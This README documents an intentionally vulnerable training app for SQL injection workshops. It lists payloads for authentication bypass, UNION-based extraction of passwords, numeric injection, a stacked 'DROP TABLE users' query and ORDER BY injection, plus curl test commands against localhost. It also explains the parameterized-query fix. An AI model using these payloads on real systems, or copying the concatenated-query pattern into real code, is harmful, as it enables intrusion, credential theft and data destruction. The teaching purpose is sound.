# ⚠️ SQL Injection Workshop - Educational Security Lab

## 🚨 CRITICAL WARNING 🚨

**THIS APPLICATION IS INTENTIONALLY VULNERABLE TO SQL INJECTION ATTACKS**

This project is designed **EXCLUSIVELY** for:
- Security training workshops
- Educational demonstrations
- Learning about SQL injection vulnerabilities
- Practicing secure coding techniques

### ⛔ DO NOT:
- ❌ Deploy this application to production
- ❌ Expose this application to the internet
- ❌ Use this code in any real-world application
- ❌ Store any real or sensitive data in this database
- ❌ Use this as a template for building applications

### ✅ ONLY USE FOR:
- ✅ Local development and training
- ✅ Learning about SQL injection attacks
- ✅ Educational security workshops
- ✅ Understanding how to identify and fix vulnerabilities

---

## 📚 Project Overview

This full-stack JavaScript application demonstrates **5 different types of SQL injection vulnerabilities**. Each vulnerability is isolated in its own endpoint and clearly documented in the code.

### Technology Stack

- **Frontend**: React 18 + Vite
- **Backend**: Node.js + Express
- **Database**: PostgreSQL
- **DB Driver**: pg (node-postgres)
- **Language**: JavaScript (no TypeScript)

### Key Features

- ❌ Raw SQL queries with string concatenation
- ❌ No parameterized queries
- ❌ No input validation or sanitization
- ❌ No ORM protection
- ❌ No authentication middleware
- ✅ Extensive comments explaining vulnerabilities
- ✅ Example SQL injection payloads provided
- ✅ Clean, readable code for learning

---

## 🎯 Demonstrated Vulnerabilities

### 1. **Authentication Bypass** (POST `/api/login`)
- **Type**: Boolean-based SQL Injection
- **Vulnerable Code**: String concatenation in WHERE clause
- **Impact**: Bypass login without knowing credentials
- **Example Payloads**:
  ```
  Email: admin@example.com' OR '1'='1' --
  Email: ' OR 1=1 --
  Email: admin@example.com' --
  ```

### 2. **Data Extraction** (GET `/api/users?search=`)
- **Type**: UNION-based SQL Injection
- **Vulnerable Code**: String concatenation in LIKE clause
- **Impact**: Extract sensitive data from database
- **Example Payloads**:
  ```
  search=%' OR '1'='1
  search=%' UNION SELECT id, email, password FROM users --
  search=%' OR role='admin' --
  ```

### 3. **Numeric SQL Injection** (GET `/api/products?min=&max=`)
- **Type**: Numeric-based SQL Injection
- **Vulnerable Code**: Direct injection of numeric values
- **Impact**: Manipulate price filters, extract data
- **Example Payloads**:
  ```
  min=0 OR 1=1 --
  max=0 UNION SELECT id, email, password FROM users --
  min=0 OR 1=1
  ```

### 4. **Destructive SQL Injection** (DELETE `/api/users/:id`)
- **Type**: Stacked queries / Mass deletion
- **Vulnerable Code**: Direct concatenation in DELETE
- **Impact**: Delete multiple records, potentially drop tables
- **Example Payloads**:
  ```
  id=1 OR 1=1
  id=1; DROP TABLE users; --
  id=1 OR role='user'
  ```

### 5. **ORDER BY Injection** (GET `/api/orders?sort=`)
- **Type**: Query logic manipulation
- **Vulnerable Code**: Direct injection in ORDER BY clause
- **Impact**: Manipulate query logic, blind SQL injection
- **Example Payloads**:
  ```
  sort=(CASE WHEN (1=1) THEN id ELSE total END)
  sort=id, (SELECT COUNT(*) FROM users)
  sort=total DESC
  ```

---

## 🛠️ Setup Instructions

### Prerequisites

Before starting, ensure you have installed:
- **Node.js** (v18 or higher)
- **npm** (comes with Node.js)
- **PostgreSQL** (v14 or higher)

### Step 1: PostgreSQL Setup

1. **Install PostgreSQL** (if not already installed):
   ```bash
   # macOS (using Homebrew)
   brew install postgresql@14
   brew services start postgresql@14

   # Ubuntu/Debian
   sudo apt update
   sudo apt install postgresql postgresql-contrib
   sudo systemctl start postgresql

   # Windows
   # Download installer from https://www.postgresql.org/download/windows/
   ```

2. **Create the database and tables**:
   ```bash
   # Connect to PostgreSQL
   psql -U postgres

   # If you need to set a password for postgres user:
   # ALTER USER postgres PASSWORD 'postgres';
   ```

3. **Run the schema script**:
   ```bash
   psql -U postgres -f database/schema.sql
   ```

4. **Seed the database**:
   ```bash
   psql -U postgres -f database/seed.sql
   ```

   You should see output showing the inserted users, products, and orders.

### Step 2: Backend Setup

1. **Navigate to backend directory**:
   ```bash
   cd backend
   ```

2. **Install dependencies**:
   ```bash
   npm install
   ```

3. **Configure environment variables**:
   ```bash
   # Create .env file from template
   cp env-template.txt .env

   # Edit .env file if needed (default should work for local PostgreSQL)
   # DATABASE_URL=postgresql://postgres:postgres@localhost:5432/sql_injection_lab
   # PORT=3000
   ```

4. **Start the backend server**:
   ```bash
   npm run dev
   ```

   You should see:
   ```
   ⚠️⚠️⚠️  WARNING: VULNERABLE APPLICATION RUNNING  ⚠️⚠️⚠️
   🚀 Server running on http://localhost:3000
   ```

### Step 3: Frontend Setup

1. **Open a new terminal** and navigate to frontend directory:
   ```bash
   cd frontend
   ```

2. **Install dependencies**:
   ```bash
   npm install
   ```

3. **Start the development server**:
   ```bash
   npm run dev
   ```

   You should see:
   ```
   VITE v5.x.x  ready in xxx ms
   ➜  Local:   http://localhost:5173/
   ```

4. **Open your browser** and visit: `http://localhost:5173`

### Alternative: Run Everything at Once

From the root directory:
```bash
# Install all dependencies
npm run setup

# Run both backend and frontend (requires two terminals)
# Terminal 1:
npm run backend

# Terminal 2:
npm run frontend
```

---

## 🎮 Using the Application

### 1. Login Page (Authentication Bypass)

**Normal Usage**:
- Email: `admin@example.com`
- Password: `admin123`

**SQL Injection Attack**:
- Email: `admin@example.com' OR '1'='1' --`
- Password: `anything`

This bypasses authentication completely!

### 2. Users Page (Data Extraction)

**Normal Usage**:
- Search: `john`

**SQL Injection Attack**:
- Search: `%' OR '1'='1`

This returns ALL users regardless of the filter!

### 3. Products Page (Numeric Injection)

**Normal Usage**:
- Min: `0`
- Max: `500`

**SQL Injection Attack**:
- Min: `0 OR 1=1 --`
- Max: `999`

This ignores the price filter!

### 4. Orders Page (ORDER BY Injection)

**Normal Usage**:
- Sort: `orders.id`

**SQL Injection Attack**:
- Sort: `orders.total DESC`
- Sort: `(CASE WHEN (1=1) THEN orders.id ELSE orders.total END)`

This allows arbitrary ORDER BY logic!

### 5. Delete User (via API Testing Tool)

Use curl, Postman, or similar:

```bash
# Normal delete (deletes user ID 4)
curl -X DELETE http://localhost:3000/api/users/4

# SQL Injection attack (deletes ALL users!)
curl -X DELETE http://localhost:3000/api/users/1%20OR%201=1
```

**⚠️ WARNING**: This will delete data! Re-run the seed script to restore.

---

## 🔍 Understanding the Vulnerabilities

### Why is String Concatenation Dangerous?

**Vulnerable Code**:
```javascript
const query = `SELECT * FROM users WHERE email = '${email}'`;
```

**What Happens**:
When user enters: `admin@example.com' OR '1'='1' --`

The query becomes:
```sql
SELECT * FROM users WHERE email = 'admin@example.com' OR '1'='1' --'
```

The `--` comments out the rest, and `'1'='1'` is always true, returning all users!

### How to Fix: Parameterized Queries

**Secure Code**:
```javascript
const query = 'SELECT * FROM users WHERE email = $1';
const result = await pool.query(query, [email]);
```

This treats user input as **data**, not as **code**.

---

## 📁 Project Structure

```
sql-injection-workshop/
├── README.md
├── package.json
├── .gitignore
├── database/
│   ├── schema.sql          # Database schema
│   └── seed.sql            # Sample data
├── backend/
│   ├── package.json
│   ├── server.js           # Express server with vulnerable endpoints
│   ├── db.js               # PostgreSQL connection
│   └── env-template.txt    # Environment variables template
└── frontend/
    ├── package.json
    ├── vite.config.js
    ├── index.html
    └── src/
        ├── main.jsx
        ├── App.jsx         # Main app with routing
        ├── styles.css      # Global styles
        └── pages/
            ├── Login.jsx   # Vulnerability #1
            ├── Users.jsx   # Vulnerability #2
            ├── Products.jsx # Vulnerability #3
            └── Orders.jsx  # Vulnerability #5
```

---

## 🎓 Learning Objectives

After completing this workshop, you should understand:

1. ✅ How SQL injection attacks work
2. ✅ Different types of SQL injection (Boolean, UNION, Numeric, ORDER BY)
3. ✅ Why string concatenation is dangerous
4. ✅ How to identify vulnerable code
5. ✅ How to fix vulnerabilities using parameterized queries
6. ✅ The importance of input validation
7. ✅ The principle of "never trust user input"

---

## 🔧 Troubleshooting

### PostgreSQL Connection Issues

**Error**: `ECONNREFUSED`
- **Solution**: Ensure PostgreSQL is running: `brew services start postgresql@14` (macOS) or `sudo systemctl start postgresql` (Linux)

**Error**: `password authentication failed`
- **Solution**: Update `DATABASE_URL` in `backend/.env` with correct credentials

### Port Already in Use

**Error**: `Port 3000 is already in use`
- **Solution**: Kill the process or change `PORT` in `backend/.env`

**Error**: `Port 5173 is already in use`
- **Solution**: Kill the process or update `vite.config.js`

### Database Not Found

**Error**: `database "sql_injection_lab" does not exist`
- **Solution**: Run `database/schema.sql` to create it

---

## 🧪 Testing SQL Injection Manually

### Using Browser DevTools

1. Open DevTools (F12)
2. Go to Network tab
3. Submit a form
4. View the request payload and response

### Using curl

```bash
# Test login endpoint
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@example.com'\'' OR '\''1'\''='\''1'\'' --","password":"anything"}'

# Test users search
curl "http://localhost:3000/api/users?search=%27%20OR%201=1%20--"

# Test products filter
curl "http://localhost:3000/api/products?min=0%20OR%201=1%20--&max=999"

# Test orders sort
curl "http://localhost:3000/api/orders?sort=orders.total%20DESC"
```

---

## 📖 Additional Resources

- [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [PortSwigger SQL Injection Guide](https://portswigger.net/web-security/sql-injection)
- [Node-postgres Documentation](https://node-postgres.com/)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)

---

## 🔄 Resetting the Database

If you've corrupted or deleted data during testing:

```bash
# Drop and recreate everything
psql -U postgres -c "DROP DATABASE IF EXISTS sql_injection_lab;"
psql -U postgres -f database/schema.sql
psql -U postgres -f database/seed.sql
```

---

## 📝 Workshop Exercise Ideas

1. **Identify**: Find all 5 vulnerabilities in the code
2. **Exploit**: Successfully execute SQL injection on each endpoint
3. **Fix**: Refactor the code to use parameterized queries
4. **Test**: Verify that attacks no longer work after fixes
5. **Extend**: Add input validation and error handling
6. **Bonus**: Implement prepared statements and stored procedures

---

## ⚖️ Legal & Ethical Notice

This software is provided for **educational purposes only**. SQL injection is illegal when performed on systems without authorization.

**Always obtain explicit permission** before testing any system for vulnerabilities.

Unauthorized access to computer systems is a crime in most jurisdictions.

---

## 📄 License

MIT License - Feel free to use this for educational purposes.

---

## 👨‍💻 About

Created for SQL injection security workshops and training sessions.

**Remember**: The goal is to learn how to **prevent** SQL injection, not how to exploit it maliciously.

Stay ethical. Stay curious. Stay secure. 🔒

---

## 🆘 Need Help?

If you encounter issues:
1. Check the Troubleshooting section
2. Verify all services are running
3. Check PostgreSQL logs: `/usr/local/var/log/postgresql@14/` (macOS)
4. Check if ports 3000 and 5173 are available

---

**⚠️ FINAL REMINDER: This application is INTENTIONALLY INSECURE. Never deploy it publicly! ⚠️**

# SQL-workshop
